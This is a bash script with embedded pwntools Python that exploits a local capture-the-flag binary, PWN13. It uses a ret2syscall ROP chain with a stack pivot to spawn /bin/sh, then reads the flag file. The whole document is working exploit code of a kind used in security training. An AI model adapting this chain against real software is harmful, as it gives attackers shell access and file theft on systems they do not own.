#!/bin/bash
# PWN13 local exploit — verify ret2syscall gets a shell
cd /home/kali/ctf/PWN13
python3 <<'PYEOF'
from pwn import *

context(arch='amd64', os='linux', log_level='info')

# --- gadgets (PIE off, base 0x400000, static binary, not stripped) ---
SUB_RSP_300_RET = 0x4009b9   # sub rsp, 0x300 ; ret   (pivot rsp into stack buffer)
POP_RAX_RET     = 0x41f854   # pop rax ; ret
POP_RDI_RET     = 0x401756   # pop rdi ; ret
POP_RSI_RET     = 0x401877   # pop rsi ; ret
POP_RDX_RET     = 0x442d06   # pop rdx ; ret
SYSCALL_RET     = 0x46f7b5   # syscall ; ret
BSS             = 0x6cc000   # writable .bss area for "/bin/sh"

def build_payload():
    rop = b''
    rop += b'A' * 16                      # buffer[0..15] skipped by pivot
    # stage 1: read(0, BSS, 8)  -> write "/bin/sh\x00" into .bss
    rop += p64(POP_RAX_RET) + p64(0)      # SYS_read = 0
    rop += p64(POP_RDI_RET) + p64(0)      # fd = 0
    rop += p64(POP_RSI_RET) + p64(BSS)    # buf
    rop += p64(POP_RDX_RET) + p64(8)      # count
    rop += p64(SYSCALL_RET)
    # stage 2: execve("/bin/sh", 0, 0)
    rop += p64(POP_RAX_RET) + p64(59)     # SYS_execve = 59
    rop += p64(POP_RDI_RET) + p64(BSS)    # "/bin/sh"
    rop += p64(POP_RSI_RET) + p64(0)      # argv = NULL
    rop += p64(POP_RDX_RET) + p64(0)      # envp = NULL
    rop += p64(SYSCALL_RET)

    payload = rop.ljust(768, b'B')        # fill 768-byte stack buffer
    payload += p64(0)                      # saved rbp (unused)
    payload += p64(SUB_RSP_300_RET)        # rip -> pivot
    assert len(payload) == 784
    return payload

io = process('./pwn13')
io.recvuntil(b'Bulls and Cows: ')
io.sendline(b'0 0 -80')                   # 0 + 0 + (-80) + 864 = 784 = 0x310
io.recvuntil(b'You are very smart! input data: ')
io.send(build_payload() + b'/bin/sh\x00') # payload (784) + "/bin/sh\0" (8), one shot

io.sendline(b'echo SHELL_OK; id; cat /flag 2>/dev/null; cat flag 2>/dev/null; ls')
print(io.recvrepeat(timeout=3))
io.interactive()
PYEOF
